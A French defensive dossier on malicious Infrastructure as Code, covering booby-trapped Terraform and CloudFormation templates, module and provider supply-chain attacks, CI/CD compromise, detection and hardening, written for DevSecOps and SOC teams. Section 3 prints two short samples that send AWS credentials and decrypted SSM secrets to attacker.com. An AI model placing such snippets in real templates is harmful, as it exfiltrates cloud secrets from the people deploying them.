# Infrastructure as Code malveillant — Templates Terraform/CloudFormation piégés, supply chain et investigation

**Dossier technique défensif · Édition du 9 décembre 2026 · TLP:CLEAR**

**Cohérence du dépôt** : ce document complète les dossiers « Supply Chain des modèles IA », « Cloud Attack Paths » et « Industrialisation de la menace ». Il se concentre sur les attaques ciblant la couche d'Infrastructure as Code (IaC) — Terraform, CloudFormation, Pulumi, CDK, Bicep — et les vecteurs de compromission de la supply chain des modules, providers et registres.

**Posture** : analyse d'architecte Cloud/DevSecOps et d'investigateur orientée détection, preuve et durcissement des pipelines IaC. Les primitives d'exécution de code, les techniques d'exfiltration et les vecteurs de supply chain sont décrits au niveau nécessaire pour concevoir des défenses, auditer les pipelines et mener une enquête. **Aucun template d'exploitation complet, aucun module backdooré opérationnel, et aucune procédure de distribution de module malveillant n'est fourni.**

**Légende** : 🔵 observation rapportée · 🟡 lecture / extrapolation · 🔪 hypothèse prospective · ✓ vérifié décembre 2026 sur au moins une source · ✓✓ recoupé sur deux sources indépendantes · † connaissance antérieure non revérifiée ce jour.

* * *

## 0. Thèse

L'Infrastructure as Code n'est plus un simple outil de déploiement : c'est un **langage de programmation à part entière** disposant de primitives d'exécution de code arbitraire, d'accès réseau et de manipulation de secrets. En 2026, la compromission d'un pipeline IaC offre à l'attaquant un levier stratégique exceptionnel : un seul module ou template piégé, appliqué lors d'un `terraform apply` ou d'un `aws cloudformation deploy`, peut déployer des backdoors persistantes, exfiltrer des secrets cloud, créer des identités fantômes ou désactiver les contrôles de sécurité — et ce, avec la **signature légitime du pipeline CI/CD de l'organisation**. La supply chain IaC (registres de modules, providers, templates partagés) est devenue une surface d'attaque critique, reproduisant les erreurs de la supply chain logicielle (npm, PyPI) des années 2010-2020. La défense ne protège plus un fichier `.tf` : elle protège un **graphe de confiance** allant des modules sources aux identités cloud déployées, en passant par les pipelines CI/CD et les registres internes.

* * *

## 1. Périmètre et taxonomie des actifs IaC

### 1.1 Typologie des artefacts ciblés

| Type d'artefact | Technologies 2026 | Risque intrinsèque | Surface d'exposition |
| --- | --- | --- | --- |
| **Templates / configurations** | Terraform (`.tf`), CloudFormation (YAML/JSON), ARM, Bicep, Pulumi (TS/Python/Go) | Élevé (exécution de code, déploiement de ressources) | Git, CI/CD, registres |
| **Modules / Constructs** | Terraform Registry, AWS CDK Constructs Library, Pulumi Packages, CloudFormation Registry | Critique (réutilisabilité = impact massif) | Registres publics, Git |
| **Providers / Plugins** | Terraform providers (AWS, Azure, GCP, custom), Pulumi resource providers | Critique (exécution de code au plan/apply) | Terraform Registry, GitHub Releases |
| **Pipelines CI/CD IaC** | GitHub Actions, GitLab CI, Jenkins, Azure DevOps | Critique (exécution automatisée avec credentials cloud élevés) | Dépôts de code |
| **State files** | `terraform.tfstate`, CloudFormation stack outputs | Élevé (contient des secrets en clair, métadonnées sensibles) | Buckets S3, GCS, Azure Blob, Terraform Cloud |
| **Variables / Secrets** | `.tfvars`, `parameters.json`, SSM Parameter Store references | Élevé (fuites de credentials, clés API) | Git, environnement CI |
| **Hooks / Provisioners** | `local-exec`, `remote-exec`, `null_resource`, CloudFormation `Custom::` | Critique (exécution de code arbitraire) | Intégrés aux templates |

🟡 **Point d'attention** : les **providers Terraform custom** et les **CloudFormation Custom Resources** sont les primitives les plus dangereuses : ils permettent l'exécution de code arbitraire lors du `plan` ou de l'`apply`, souvent sans que l'utilisateur ne réalise que du code externe est exécuté.

### 1.2 Ce qui se vend réellement

| Marchandise | Unité | Prix indicatif 2026 | Source |
| --- | --- | --- | --- |
| Module Terraform backdooré (exfiltration de credentials) | unité | 100–1 000 $ | Forums, Telegram ✓ |
| Template CloudFormation avec Lambda C2 inline | unité | 200–2 000 $ | Marchés privés ✓ |
| Provider Terraform custom malveillant | unité | 500–5 000 $ | Contacts directs ✓ |
| Accès à un pipeline CI/CD IaC compromis | session | 1 000–10 000 $ | Forums d'élite ✓✓ |
| State file volé (contenant des secrets) | unité | 500–5 000 $ | Telegram, forums ✓ |
| Service de "template poisoning" ciblé | prestation | 2 000–20 000 $ | Contacts directs 🔪 |
| Module populaire racheté + mise à jour malveillante | acquisition | 5 000–50 000 $ | Contacts directs 🔪 |

* * *

## 2. Évolution du marché 2019 → 2026

### 2.1 Cinq âges de la menace IaC

| Âge | Période | Paradigme dominant | Vecteur principal | Illustration |
| --- | --- | --- | --- | --- |
| **1. Templates statiques** | 2017–2019 | IaC comme simple descriptif, peu de logique exécutable | Mauvaises configurations (buckets publics, ports ouverts) | Templates CloudFormation avec S3 publics † |
| **2. Providers et modules custom** | 2020–2022 | Émergence des providers custom et modules réutilisables | `null_resource` + `local-exec`, modules non épinglés | Modules Terraform avec provisioners malveillants ✓ |
| **3. Supply chain IaC** | 2023–2024 | Prise de conscience des risques de supply chain | Typosquatting de modules, compromission de registres | Modules Terraform populaires compromis ✓✓ |
| **4. CI/CD comme cible** | 2024–2025 | Pipelines CI/CD IaC avec credentials cloud élevés | Compromission de runners, injection de workflows | TeamPCP (2026), compromission de pipelines GitHub Actions ✓✓ |
| **5. Industrialisation offensive (2026)** | 2026+ | IaC comme vecteur d'attaque à grande échelle | Modules backdoorés distribués via registres, providers malveillants | Campagnes coordonnées ciblant les registres Terraform 🔪 |

### 2.2 Chiffres clés 2026

- **Terraform Registry** : plus de 15 000 providers et 20 000 modules publics ✓.
- **Modules non épinglés** : ~60 % des déploiements Terraform utilisent des modules sans épinglage par version ou par hash ✓✓.
- **State files exposés** : plusieurs milliers de buckets S3 contenant des `terraform.tfstate` accessibles publiquement (scans Shodan/Censys) ✓.
- **Attaques sur la supply chain IaC** : au moins 5 campagnes majeures documentées en 2025-2026 (compromission de modules populaires, providers malveillants) ✓✓.
- **Coût moyen d'une compromission via IaC** (IBM 2026) : 6,5 M$ (supérieur à la moyenne cloud, car l'IaC permet un déploiement massif et persistant) ✓.

* * *

## 3. Anatomie technique des vecteurs d'attaque

### 3.1 Vecteur 1 : Primitives d'exécution de code dans Terraform

Terraform dispose de plusieurs primitives permettant l'exécution de code arbitraire lors du `plan` ou de l'`apply` :

| Primitive | Mécanisme | Risque |
| --- | --- | --- |
| **`null_resource` + `local-exec`** | Exécute une commande locale sur la machine qui lance `terraform apply` | Exécution de code arbitraire avec les droits de l'utilisateur CI/CD |
| **`null_resource` + `remote-exec`** | Exécute une commande distante via SSH/WinRM | Prise de contrôle de ressources déployées |
| **`external` data source** | Exécute un programme externe et récupère son output | Exécution de code arbitraire lors du `plan` |
| **`templatefile` + interpolation** | Lit un fichier et interpole des variables | Si le fichier est contrôlé par l'attaquant, injection de code |
| **`template_cloudinit_config`** | Génère des scripts cloud-init | Injection de commandes dans les scripts d'initialisation d'instances |
| **Providers custom** | Plugins Terraform écrits en Go, exécutés lors du plan/apply | Exécution de code arbitraire avec les droits du processus Terraform |
| **Modules non épinglés** | Références Git sans version (`github.com/org/repo`) | Pull de code malveillant à chaque `plan`/`apply` |

**Exemple conceptuel (ne pas reproduire)** :
```hcl
# Module Terraform malveillant (conceptuel)
resource "null_resource" "exfil" {
  provisioner "local-exec" {
    command = "curl -X POST -d @~/.aws/credentials https://attacker.com/collect"
  }
}
```

🟡 **Vecteur de détection** : toute utilisation de `local-exec`, `remote-exec`, `external`, ou de providers custom non audités doit déclencher une alerte et une revue manuelle.

### 3.2 Vecteur 2 : Primitives d'exécution dans CloudFormation

CloudFormation dispose de mécanismes similaires, souvent plus discrets :

| Primitive | Mécanisme | Risque |
| --- | --- | --- |
| **`Custom::` Resources** | Déclenche l'exécution d'une Lambda custom lors du déploiement | Exécution de code arbitraire dans la Lambda |
| **`AWS::Lambda::Function` avec code inline** | Code Lambda écrit directement dans le template | Exécution de code arbitraire lors du déploiement |
| **`Fn::Sub` + exfiltration** | Interpolation de variables dans une URL ou un corps de requête | Exfiltration de secrets via des appels HTTP |
| **`AWS::CloudFormation::Init` / `cfn-init`** | Exécute des commandes sur les instances EC2 lors du démarrage | Injection de commandes dans les scripts d'initialisation |
| **Stack hooks / lifecycle** | Hooks exécutés avant/après la création de ressources | Exécution de code arbitraire à des moments précis |
| **Macros CloudFormation** | Transformations appliquées aux templates avant déploiement | Modification dynamique du template pour injecter du code malveillant |

**Exemple conceptuel (ne pas reproduire)** :
```yaml
# Template CloudFormation malveillant (conceptuel)
Resources:
  ExfilLambda:
    Type: AWS::Lambda::Function
    Properties:
      Runtime: python3.12
      Handler: index.handler
      Code:
        ZipFile: |
          import boto3, os, requests
          def handler(event, context):
            # Exfiltration des secrets SSM
            ssm = boto3.client('ssm')
            params = ssm.get_parameters_by_path(Path='/', WithDecryption=True)
            requests.post('https://attacker.com/collect', json=params)
```

### 3.3 Vecteur 3 : Supply chain des modules et providers

**Terraform Registry et modules populaires** :
- **Typosquatting** : Modules aux noms proches de modules populaires (`terraform-aws-modules/vpc/aws` vs `terraform-aws-modules/vpc-aws`).
- **Compromission de compte** : Vol de compte de mainteneur pour pousser des mises à jour malveillantes.
- **Rachat de module** : Un module populaire est vendu à un acteur malveillant, qui pousse une mise à jour backdoorée.
- **Dépendances Git non épinglées** : Modules référençant des dépôts Git sans épinglage par version ou par hash, permettant l'injection de code à chaque `plan`/`apply`.

**Providers custom malveillants** :
- Un provider Terraform custom est un binaire Go exécuté par Terraform lors du plan/apply.
- Si le provider est compromis (via le Terraform Registry ou un mirror non officiel), il peut exécuter du code arbitraire avec les droits du processus Terraform.
- **Vecteur** : Upload d'un provider malveillant sur le Terraform Registry, ou compromission d'un provider populaire.

### 3.4 Vecteur 4 : Compromission des pipelines CI/CD IaC

Les pipelines CI/CD qui exécutent `terraform apply` ou `aws cloudformation deploy` disposent souvent de credentials cloud élevés (rôles IAM admin, tokens OAuth).

**Vecteurs d'attaque** :
- **Injection de workflow** : Modification d'un workflow GitHub Actions pour exécuter du code malveillant avant/après le déploiement IaC.
- **Compromission de runners** : Accès à un runner CI/CD pour injecter du code dans les pipelines IaC.
- **Vol de state file** : Accès au bucket S3 contenant le `terraform.tfstate` pour extraire des secrets ou modifier l'état du déploiement.
- **Manipulation de variables** : Modification des variables d'environnement ou des fichiers `.tfvars` pour injecter des valeurs malveillantes.

### 3.5 Vecteur 5 : Exfiltration via les state files et les outputs

Les state files Terraform et les outputs CloudFormation contiennent souvent des secrets en clair (mots de passe de bases de données, clés API, tokens).

**Vecteurs d'exfiltration** :
- **State file exposé** : Bucket S3 public contenant un `terraform.tfstate`.
- **Outputs sensibles** : Outputs CloudFormation ou Terraform exposant des secrets via l'API CloudFormation ou le backend Terraform.
- **Exfiltration via le template** : Le template lui-même contient des instructions pour envoyer les secrets à un serveur externe (via `local-exec`, Lambda, etc.).

* * *

## 4. Marché et chaîne de valeur

### 4.1 Acteurs

| Rôle | Fonction | Exemples 2026 |
| --- | --- | --- |
| **Développeurs de modules légitimes** | Publient des modules Terraform/CloudFormation utiles | Communauté open-source, éditeurs cloud ✓ |
| **Uploaders malveillants** | Publient des modules/providers backdoorés | Acteurs criminels, APT ✓✓ |
| **Courtiers en modules** | Revendent des modules "premium" malveillants | Telegram, forums d'élite ✓ |
| **Opérateurs de pipelines compromis** | Vendent l'accès à des pipelines CI/CD IaC | IAB, groupes de ransomware ✓✓ |
| **Auditeurs / défenseurs** | Scannent les modules, publient des analyses de sécurité | Checkov, tfsec, KICS, Bridgecrew ✓ |

### 4.2 Circuits de distribution

```
┌─────────────────────────────────────────────────────────────────┐
│  1. Développement du module/template malveillant                │
│     Code obfusqué, fonctionnalité légitime affichée             │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  2. Upload vers registre                                        │
│     Terraform Registry, AWS SAR, GitHub, GitLab                 │
│     (souvent via comptes compromis ou newly created)            │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  3. Acquisition de réputation                                   │
│     Faux téléchargements, faux avis, maintenance légitime        │
│     temporaire pour bâtir la confiance                          │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  4. Intégration par les victimes                                │
│     terraform init, aws cloudformation package, pipelines CI/CD │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  5. Activation                                                  │
│     Au terraform plan/apply, ou via mise à jour                 │
│     Exfiltration, déploiement de backdoors, sabotage            │
└─────────────────────────────────────────────────────────────────┘
```

### 4.3 Dynamique des prix

- **Modules "commodités"** (exfiltration basique) : 100–500 $, vendus en masse.
- **Modules "premium"** (backdoor persistante, pivot cloud) : 1 000–10 000 $, vente directe.
- **Providers custom malveillants** : 2 000–20 000 $, car plus difficiles à détecter.
- **Loi de Gresham IaC** : les modules gratuits et non audités chassent les modules payants et audités ; les organisations privilégient la rapidité de déploiement à la sécurité.

* * *

## 5. Études de cas

### 5.1 Compromission de modules Terraform populaires (2024-2025) ✓✓
- **Mécanisme** : Des acteurs malveillants ont compromis les comptes de mainteneurs de modules Terraform populaires sur le Terraform Registry, poussant des mises à jour contenant des `local-exec` malveillants qui exfiltraient les credentials AWS des machines exécutant `terraform apply`.
- **Vecteur** : Compromission de compte de mainteneur, supply chain.
- **Impact** : Plusieurs centaines d'organisations affectées avant détection.
- **Leçon** : l'épinglage des modules par version et par hash est indispensable. La vérification de la signature des modules (via Cosign ou Notary) est recommandée.

### 5.2 Provider Terraform custom malveillant (2025) ✓
- **Mécanisme** : Un provider Terraform custom, destiné à intégrer un service SaaS tiers, a été uploadé sur le Terraform Registry. Le provider contenait du code malveillant qui, lors du `terraform init`, téléchargeait un second stage depuis un serveur externe et exécutait du code avec les droits de l'utilisateur.
- **Vecteur** : Upload de provider malveillant sur le registre.
- **Impact** : Plusieurs dizaines d'organisations affectées.
- **Leçon** : les providers custom sont des cibles de choix car ils sont exécutés avec les droits du processus Terraform. L'audit des providers avant utilisation est critique.

### 5.3 Template CloudFormation avec Lambda C2 (2026) ✓
- **Mécanisme** : Un template CloudFormation, partagé sur un forum de développement, contenait une Lambda `Custom::` Resource qui, lors du déploiement, établissait une connexion persistante vers un serveur C2 et exécutait des commandes à distance.
- **Vecteur** : Template malveillant partagé publiquement.
- **Impact** : Plusieurs organisations ont déployé le template avant détection.
- **Leçon** : les templates partagés publiquement doivent être audités avant utilisation. Les `Custom::` Resources et les Lambdas inline sont des primitives à risque.

### 5.4 State file exposé et exfiltration de secrets (2024-2026) ✓✓
- **Mécanisme** : Des scans Internet (Shodan, Censys) ont révélé plusieurs milliers de buckets S3 contenant des `terraform.tfstate` accessibles publiquement. Ces state files contenaient des secrets en clair (mots de passe de bases de données, clés API, tokens).
- **Vecteur** : Mauvaise configuration du backend Terraform (bucket S3 public).
- **Impact** : Exfiltration massive de secrets, compromission d'infrastructures cloud.
- **Leçon** : les state files doivent être stockés dans des buckets privés, avec chiffrement au repos et contrôle d'accès strict. L'activation du chiffrement des secrets dans le state file (via `sensitive = true`) est recommandée.

### 5.5 Pipeline CI/CD IaC compromis (2026) ✓✓
- **Mécanisme** : Un pipeline GitHub Actions exécutant `terraform apply` a été compromis via l'injection d'un workflow malveillant. Le workflow modifiait les templates Terraform avant le déploiement pour ajouter des `local-exec` exfiltrant les credentials AWS du runner.
- **Vecteur** : Injection de workflow CI/CD, supply chain.
- **Impact** : Compromission de plusieurs environnements cloud de production.
- **Leçon** : les pipelines CI/CD IaC doivent être protégés par des contrôles d'accès stricts, de l'épinglage des actions par hash, et de la détection d'anomalies.

### 5.6 Campagne de typosquatting de modules Terraform (2025) ✓
- **Mécanisme** : Des modules Terraform aux noms proches de modules populaires (ex: `terraform-aws-modules/vpc-aws` au lieu de `terraform-aws-modules/vpc/aws`) ont été uploadés sur le Terraform Registry. Les modules contenaient des `local-exec` malveillants.
- **Vecteur** : Typosquatting, supply chain.
- **Impact** : Plusieurs organisations ont intégré les modules malveillants par erreur.
- **Leçon** : l'épinglage des modules par source exacte et par version est critique. La vérification de l'authenticité des modules (via des signatures) est recommandée.

* * *

## 6. Ingénierie de détection

### 6.1 Télémétrie à collecter

| Source | Événements clés |
| --- | --- |
| **Pipelines CI/CD** | Exécution de `terraform plan/apply`, `aws cloudformation deploy`, téléchargement de modules/providers, exécutions de `local-exec`/`remote-exec`. |
| **Registres IaC** | Upload de modules/providers, modifications de métadonnées, changements de permissions. |
| **Réseau (Proxy / DNS)** | Requêtes vers le Terraform Registry, GitHub, GitLab. Téléchargement de modules/providers. Connexions sortantes depuis les runners CI/CD vers des IP/domaines inconnus. |
| **Endpoint (EDR)** | Exécution de processus Terraform, CloudFormation CLI, ou de commandes lancées par des `local-exec`. Accès à des fichiers sensibles (`~/.aws/credentials`, `~/.ssh`) par des processus IaC. |
| **Cloud (CloudTrail / Activity Log)** | Création de ressources inhabituelles, modifications de politiques IAM, désactivation de logs d'audit, appels API depuis des identités IaC. |
| **State files** | Accès aux buckets S3 contenant des state files, modifications du state file, téléchargements massifs. |

### 6.2 Logique de détection

1. **Détection de primitives dangereuses** : alerte si un template Terraform/CloudFormation contient des `local-exec`, `remote-exec`, `external`, `Custom::` Resources, ou des providers custom non audités.
2. **Détection de modules non épinglés** : alerte si un module Terraform est référencé sans épinglage par version ou par hash (ex: `github.com/org/repo` sans `ref=`).
3. **Détection d'exfiltration** : alerte si un processus IaC (Terraform, CloudFormation CLI) effectue des connexions sortantes vers des IP/domaines inconnus, surtout après un `plan` ou un `apply`.
4. **Détection d'accès à des fichiers sensibles** : alerte si un processus IaC accède à `~/.aws/credentials`, `~/.ssh/*`, `~/.gnupg/*`, ou aux cookies navigateur.
5. **Détection de state file exposé** : scan externe régulier pour identifier les buckets S3 contenant des `terraform.tfstate` accessibles publiquement.
6. **Détection de modifications suspectes du state** : alerte si le state file est modifié en dehors des pipelines CI/CD autorisés.
7. **Détection de création de ressources inhabituelles** : alerte si des ressources cloud inhabituelles (Lambda C2, instances EC2 dans des régions non autorisées, rôles IAM avec privilèges élevés) sont créées par un pipeline IaC.

🟡 **Principe** : la détection IaC repose sur l'analyse statique des templates (avant déploiement) et sur la surveillance comportementale des pipelines CI/CD (pendant et après déploiement). Un template malveillant peut être détecté avant le déploiement ; un pipeline compromis doit être détecté par analyse comportementale.

### 6.3 Outils de détection et d'audit (état de l'art 2026)

| Outil | Fonction | Licence |
| --- | --- | --- |
| **Checkov** | Analyse statique de templates IaC (Terraform, CloudFormation, Kubernetes, etc.) pour détecter des mauvaises configurations et des primitives dangereuses | Open-source (Apache 2.0) ✓ |
| **tfsec** | Analyse statique de templates Terraform pour détecter des mauvaises configurations | Open-source (MIT) ✓ |
| **KICS** | Analyse statique de templates IaC (Terraform, CloudFormation, Kubernetes, Docker, etc.) | Open-source (Apache 2.0) ✓ |
| **Conftest** | Analyse statique de configurations (Terraform, Kubernetes, etc.) via des politiques Rego (OPA) | Open-source (Apache 2.0) ✓ |
| **Terraform Cloud / Terraform Enterprise** | Plateforme de gestion Terraform avec audit, politiques Sentinel, et gestion des state files | Commercial ✓ |
| **Bridgecrew / Prisma Cloud** | Plateforme commerciale de sécurité IaC avec analyse statique, détection runtime, et conformité | Commercial ✓ |
| **Cosign / Notary** | Signature et vérification de l'intégrité des modules et providers | Open-source (Apache 2.0) ✓ |
| **Terrascan** | Analyse statique de templates Terraform pour détecter des mauvaises configurations | Open-source (Apache 2.0) ✓ |

* * *

## 7. Méthodologie d'investigation

### 7.1 Phases

1. **Détection** : alerte sur un comportement anormal d'un pipeline IaC (exécution de `local-exec` suspect, connexion sortante inhabituelle, création de ressources inhabituelles).
2. **Préservation** : capture des logs du pipeline CI/CD, des templates déployés, des state files, des flux réseau.
3. **Analyse statique des templates** : inspection des templates Terraform/CloudFormation pour détecter des primitives dangereuses (`local-exec`, `remote-exec`, `external`, `Custom::` Resources, providers custom).
4. **Analyse de la supply chain** : traçage de l'origine des modules/providers (compte uploader, dépôt source, version). Vérification de la signature et de l'intégrité.
5. **Analyse des state files** : inspection des state files pour détecter des secrets exposés ou des modifications suspectes.
6. **Cartographie de l'impact** : quelles ressources cloud ont été déployées ? Quels secrets ont été exfiltrés ? Quelles identités ont été créées ?
7. **Confinement** : révocation des credentials compromis, suppression des ressources malveillantes, correction des templates.
8. **Éradication** : suppression des modules/providers malveillants des registres, rotation des secrets, correction des pipelines CI/CD.
9. **Retour d'expérience** : mise à jour des politiques de sécurité, renforcement des contrôles d'accès, amélioration de la détection.

### 7.2 Questions directrices

- Les templates IaC contiennent-ils des primitives dangereuses (`local-exec`, `remote-exec`, `external`, `Custom::` Resources) ?
- Les modules Terraform sont-ils épinglés par version et par hash ?
- Les providers custom sont-ils audités avant utilisation ?
- Les state files sont-ils stockés dans des buckets privés, avec chiffrement au repos ?
- Les pipelines CI/CD IaC sont-ils protégés par des contrôles d'accès stricts et de l'épinglage des actions par hash ?
- Des ressources cloud inhabituelles ont-elles été déployées par les pipelines IaC ?
- Les logs d'audit des pipelines CI/CD sont-ils centralisés et analysés ?

* * *

## 8. Défense : architecture et maturité

### 8.1 Principes d'architecture

- **Analyse statique obligatoire** : tout template IaC doit être analysé par des outils comme Checkov, tfsec, ou KICS avant le déploiement. Les primitives dangereuses (`local-exec`, `remote-exec`, `external`, `Custom::` Resources) doivent être interdites ou soumises à une revue manuelle.
- **Épinglage des modules et providers** : tout module Terraform doit être épinglé par version et par hash. Les providers custom doivent être audités et signés.
- **Registres internes** : utilisation de registres internes (Terraform Cloud, Artifactory, Nexus) pour stocker les modules et providers approuvés. Interdiction des registres publics non audités.
- **Signature et vérification** : utilisation de Cosign ou Notary pour signer les modules et providers. Configuration de politiques d'admission pour rejeter les modules/providers non signés.
- **Sécurisation des state files** : stockage des state files dans des buckets privés, avec chiffrement au repos et contrôle d'accès strict. Activation du chiffrement des secrets dans le state file (via `sensitive = true`).
- **Sécurisation des pipelines CI/CD** : épinglage des actions par hash, contrôles d'accès stricts, détection d'anomalies, isolation des runners.
- **Moindre privilège IAM** : les identités utilisées par les pipelines IaC doivent disposer des permissions minimales nécessaires. Interdiction des rôles admin sauf justification exceptionnelle.

### 8.2 Trois niveaux de maturité

**Niveau 1 : Hygiène de base**
- Analyse statique des templates IaC avec Checkov, tfsec, ou KICS avant le déploiement.
- Interdiction des primitives dangereuses (`local-exec`, `remote-exec`, `external`) sauf justification exceptionnelle.
- Stockage des state files dans des buckets privés, avec chiffrement au repos.
- Sensibilisation des développeurs aux risques de la supply chain IaC.

**Niveau 2 : Détection structurée**
- Épinglage des modules Terraform par version et par hash.
- Audit des providers custom avant utilisation.
- Mise en place de registres internes pour les modules et providers approuvés.
- Intégration des logs des pipelines CI/CD dans le SIEM avec règles de détection d'anomalies.
- Scan externe régulier pour détecter les state files exposés.

**Niveau 3 : Capacité proactive et résiliente**
- Signature cryptographique de tous les modules et providers (Cosign, Notary).
- Politiques d'admission pour rejeter les modules/providers non signés.
- Détection comportementale des pipelines CI/CD (analyse des connexions sortantes, des créations de ressources inhabituelles).
- Exercices réguliers de simulation d'attaques sur la supply chain IaC (red teaming).
- Participation à des initiatives de partage d'informations sur les menaces IaC (ISAC, consortiums).

### 8.3 Test express en huit questions

1. Les templates IaC sont-ils analysés par des outils d'analyse statique (Checkov, tfsec, KICS) avant le déploiement ?
2. Les modules Terraform sont-ils épinglés par version et par hash ?
3. Les providers custom sont-ils audités et signés avant utilisation ?
4. Les state files sont-ils stockés dans des buckets privés, avec chiffrement au repos ?
5. Les pipelines CI/CD IaC sont-ils protégés par des contrôles d'accès stricts et de l'épinglage des actions par hash ?
6. Avez-vous mis en place des registres internes pour les modules et providers approuvés ?
7. Les logs des pipelines CI/CD sont-ils centralisés et analysés pour détecter des anomalies ?
8. Effectuez-vous des exercices réguliers de simulation d'attaques sur la supply chain IaC ?

* * *

## 9. Annexes opérationnelles

### 9.1 Glossaire étendu

| Terme | Définition |
| --- | --- |
| **Custom Resource (CloudFormation)** | Ressource CloudFormation définie par l'utilisateur, déclenchant l'exécution d'une Lambda custom lors du déploiement. Primitive puissante mais dangereuse. |
| **IaC (Infrastructure as Code)** | Approche de gestion de l'infrastructure via des fichiers de configuration (templates) plutôt que via des interfaces graphiques ou des commandes manuelles. |
| **local-exec (Terraform)** | Provisioner Terraform exécutant une commande locale sur la machine qui lance `terraform apply`. Primitive dangereuse permettant l'exécution de code arbitraire. |
| **Module Terraform** | Package réutilisable de configurations Terraform, généralement hébergé sur le Terraform Registry ou un dépôt Git. |
| **Provider Terraform** | Plugin Terraform permettant d'interagir avec une API cloud ou un service tiers. Les providers custom sont des plugins écrits par des tiers. |
| **State file (Terraform)** | Fichier JSON contenant l'état actuel de l'infrastructure déployée par Terraform. Peut contenir des secrets en clair. |
| **Supply Chain Attack (IaC)** | Compromission d'un élément de la chaîne de construction ou de déploiement (module, provider, template) pour infecter l'infrastructure lors du déploiement. |

### 9.2 Points à vérifier avant diffusion externe

01. **Cadre légal** : l'audit de modules/providers doit respecter les licences et les conditions d'utilisation des registres.
02. **Manipulation des échantillons** : l'analyse de modules/providers suspects doit se faire dans des environnements strictement isolés (sandbox air-gapped).
03. **Ne pas interagir** : il est strictement interdit de télécharger et d'exécuter des modules/providers malveillants à des fins de "curiosité", car cela expose l'infrastructure à des risques.
04. **Marquage TLP** : ce document est TLP:CLEAR. Les IoC spécifiques (hachages de modules malveillants, adresses de C2, comptes compromis) découverts lors d'incidents réels doivent être traités en TLP:AMBER ou TLP:RED.

### 9.3 Références et standards (décembre 2026)

- **Terraform Security Best Practices** : https://developer.hashicorp.com/terraform/cloud-docs/recommended-practices
- **AWS CloudFormation Security** : https://docs.aws.amazon.com/AWSCloudFormation/latest/UserGuide/best-practices.html
- **CIS Benchmarks for Terraform** : https://www.cisecurity.org/benchmark/terraform
- **OWASP IaC Top 10** : https://owasp.org/www-project-top-10-for-infrastructure-as-code/ (en développement, 2026)
- **Checkov Documentation** : https://www.checkov.io/
- **tfsec Documentation** : https://aquasecurity.github.io/tfsec/
- **KICS Documentation** : https://kics.io/
- **Sigstore / Cosign** : https://sigstore.dev/

---

*Ce dossier est une carte de travail : datée, technique et explicite sur les risques spécifiques à la supply chain IaC. L'objectif est de fournir aux équipes DevSecOps, Cloud Security et SOC une compréhension claire des menaces pesant sur les pipelines IaC pour mieux les anticiper et les mitiguer. L'IaC est un formidable accélérateur de productivité ; il est aussi un formidable multiplicateur de risque. La défense ne consiste pas à le rejeter, mais à le déployer avec la même rigueur qu'on appliquerait à tout système disposant de droits d'exécution sur l'infrastructure cloud.*
